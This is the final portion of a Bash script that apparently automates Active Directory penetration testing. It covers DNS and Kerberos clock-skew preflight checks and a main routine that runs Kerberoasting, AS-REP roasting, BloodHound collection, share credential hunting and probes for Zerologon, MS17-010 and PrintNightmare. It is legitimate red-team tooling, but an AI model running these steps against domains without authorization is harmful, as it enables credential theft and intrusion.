                    warn_block "DNS PREFLIGHT FAILURE — BLOODHOUND WILL FAIL SILENTLY" \
                        "DC FQDN '${DC_FQDN}' does NOT resolve locally." \
                        "Could not write to /etc/hosts (sudo may not be available)." \
                        "" \
                        "BloodHound collection and impacket Kerberos tools WILL FAIL." \
                        "" \
                        "Fix this NOW before continuing:" \
                        "  echo '${DC_IP}  ${DC_FQDN}' | sudo tee -a /etc/hosts"
                    preflight_fail=1
                fi
            fi
        fi
    fi

    # ── Kerberos clock skew check ────────────────────────────────────────────
    info "Checking Kerberos clock skew against DC (${DC_IP})..."
    local dc_time_str
    dc_time_str=$(nmap -n -Pn -p 445 --script smb2-time "${DC_IP}" 2>/dev/null \
        | grep -oP "date: \K[\d\-T:+]+" | head -1)

    if [[ -z "$dc_time_str" ]]; then
        # smb2-time gave us nothing (common over a tunnel if 445 probing is flaky).
        # Don't silently skip — sync the clock directly off the DC so Kerberos still
        # works for the roasting / getTGT steps.
        invest "Could not measure skew via smb2-time — syncing directly off the DC (${DC_IP})..."
        if _sync_clock_to_dc; then
            ok "Clock synced directly with DC — Kerberos skew should now be within tolerance"
        else
            invest "Direct NTP sync failed — if Kerberos errors with KRB_AP_ERR_SKEW, run: sudo ntpdate -u ${DC_IP}"
        fi
    else
        local dc_epoch local_epoch skew abs_skew
        dc_epoch=$(date -d "$dc_time_str" +%s 2>/dev/null)
        local_epoch=$(date +%s)

        if [[ -z "$dc_epoch" ]]; then
            invest "Could not parse DC time '${dc_time_str}' — skipping clock skew check"
        else
            skew=$(( dc_epoch - local_epoch ))
            abs_skew=$(( skew < 0 ? -skew : skew ))

            if [[ $abs_skew -le 60 ]]; then
                ok "Clock skew: ${skew}s — well within Kerberos tolerance"
            elif [[ $abs_skew -le 270 ]]; then
                invest "Clock skew: ${abs_skew}s — approaching 5-min Kerberos limit"
                invest "  Consider syncing: sudo ntpdate -u ${DC_IP}"
            else
                warn_block "CLOCK SKEW ${abs_skew}s — KERBEROS WILL REJECT ALL TICKETS" \
                    "Local clock differs from DC by ${abs_skew} seconds." \
                    "Kerberos enforces a 300s (5-minute) maximum skew." \
                    "GetUserSPNs, getTGT, BloodHound, and all TGS requests WILL FAIL." \
                    "" \
                    "Attempting auto-sync with DC..."
                if _sync_clock_to_dc "$dc_epoch"; then
                    ok "Clock synced with DC (skew was ${abs_skew}s)"
                else
                    warn_block "CLOCK SYNC FAILED — FIX BEFORE CONTINUING" \
                        "Clock skew is ${abs_skew}s and auto-sync failed." \
                        "Kerberoasting, AS-REP, BloodHound, getTGT WILL ALL FAIL." \
                        "" \
                        "Sync manually right now:" \
                        "  sudo ntpdate -u ${DC_IP}" \
                        "  -- or --" \
                        "  sudo chronyd -q \"server ${DC_IP} iburst\""
                    preflight_fail=1
                fi
            fi
        fi
    fi

    # ── Pre-flight result ────────────────────────────────────────────────────
    if [[ $preflight_fail -eq 1 ]]; then
        warn_block "PRE-FLIGHT INCOMPLETE — REVIEW ERRORS ABOVE" \
            "One or more pre-flight checks failed." \
            "Enumeration will continue but some steps may produce" \
            "incomplete or silently incorrect results." \
            "Address the issues above for reliable output."
    else
        ok "All pre-flight checks passed — proceeding with enumeration"
    fi
}

# ════════════════════════════════════════════════════════════════════════════
# MAIN
# ════════════════════════════════════════════════════════════════════════════

main() {
    parse_args "$@"
    setup_dirs
    # One Ctrl+C = skip current step; two within 2s = quit (handler defined above).
    trap _on_int INT
    _rerun_recover_globals
    check_tools
    print_banner

    # Pre-flight — must run before any enumeration
    preflight_check

    # Group A — Validation & Discovery
    check_credentials
    # Abort immediately if the supplied credentials failed on EVERY protocol.
    # After check_credentials, AUTH_OK=0 only when nothing authenticated at all
    # (any successful protocol sets AUTH_OK=1), so this never trips on the
    # LDAP-filtered-but-SMB-works edge case. Stops ~20 downstream checks — incl.
    # the non-ldap_gate quick-wins — from running with known-bad creds.
    if [[ $AUTH_OK -eq 0 ]]; then
        warn_block "INVALID CREDENTIALS" \
            "All authentication attempts failed on every open protocol." \
            "User: ${DOMAIN_SHORT}\\${AD_USER}" \
            "" \
            "Nothing further will run — every remaining check needs a valid credential." \
            "Verify the username, password/hash, and domain, then re-run."
        print_summary
        echo -e "\n${RED}${BOLD}  !!! INVALID CREDENTIALS — ABORTING !!!${NC}\n"
        exit 2
    fi
    if [[ -n "$RERUN_FROM" ]]; then
        _rerun_skip 2 "DC DNS Resolution"
        _rerun_skip 3 "Network Discovery"
    else
        check_dns
        check_network
    fi

    # Group B — LDAP / AD Enumeration
    if [[ -n "$RERUN_FROM" ]]; then
        _rerun_skip 4 "Password Policy"
        _rerun_skip 5 "User Enumeration"
        _rerun_skip 6 "Group Enumeration"
        _rerun_skip 7 "Computer Enumeration"
    else
        check_password_policy
        check_users
        check_groups
        check_computers
    fi
    # LAPS readability + PSOs ALWAYS re-run — which accounts can read LAPS varies
    # by credential, so this is exactly the kind of "additional access" a second
    # user needs checking for.
    check_laps_pso
    if [[ -n "$RERUN_FROM" ]]; then
        _rerun_skip 8 "SPN Pre-auth"
        _rerun_skip 23 "enum4linux-ng"
    else
        check_spn_preauth
        check_enum4linux_ng
    fi

    # Group C — BloodHound (same AD graph regardless of which valid cred collects it)
    if [[ -n "$RERUN_FROM" ]]; then
        _rerun_skip 9 "BloodHound"
    else
        collect_bloodhound
    fi

    # Group D — Credential Attacks (same SPN/AS-REP accounts for every credential)
    if [[ -n "$RERUN_FROM" ]]; then
        _rerun_skip 10 "Kerberoasting"
        _rerun_skip 11 "AS-REP Roasting"
    else
        check_kerberoasting
        check_asrep
    fi

    # Group E — SMB Shares — ALWAYS re-run: share/file access is exactly what
    # differs between credentials and the main reason to rerun at all.
    check_shares
    if [[ -n "$RERUN_FROM" ]]; then
        _rerun_skip 13 "SYSVOL GPP"
    else
        check_sysvol
    fi

    # Group F — ADCS — ALWAYS re-run: template enrollment rights are per-account.
    check_adcs

    # Group G — Delegation / MAQ (domain-wide config, not credential-dependent)
    if [[ -n "$RERUN_FROM" ]]; then
        _rerun_skip 16 "Unconstrained Delegation"
        _rerun_skip 17 "Constrained Delegation"
        _rerun_skip 18 "Machine Account Quota"
    else
        check_delegation
        check_maq
    fi

    # Group H — Quick Wins
    if [[ -n "$RERUN_FROM" ]]; then
        # Host-level CVE probes and NoPac detection — same answer for any credential.
        _rerun_skip 25 "Zerologon"
        _rerun_skip 26 "MS17-010"
        _rerun_skip 27 "SMBGhost"
        _rerun_skip 28 "PrintNightmare"
        _rerun_skip 19 "NoPac"
    else
        check_vuln_probes
        check_nopac
    fi
    check_spooler
    check_mssql
    check_user_access

    # Spidering runs LAST (after all AD findings) so its large file listings don't bury
    # the ADCS/delegation/quick-win output. check_spider = metadata index (newest-first),
    # then check_content_hunt = the slow content credential grep.
    check_spider
    check_content_hunt

    print_summary
}

main "$@"
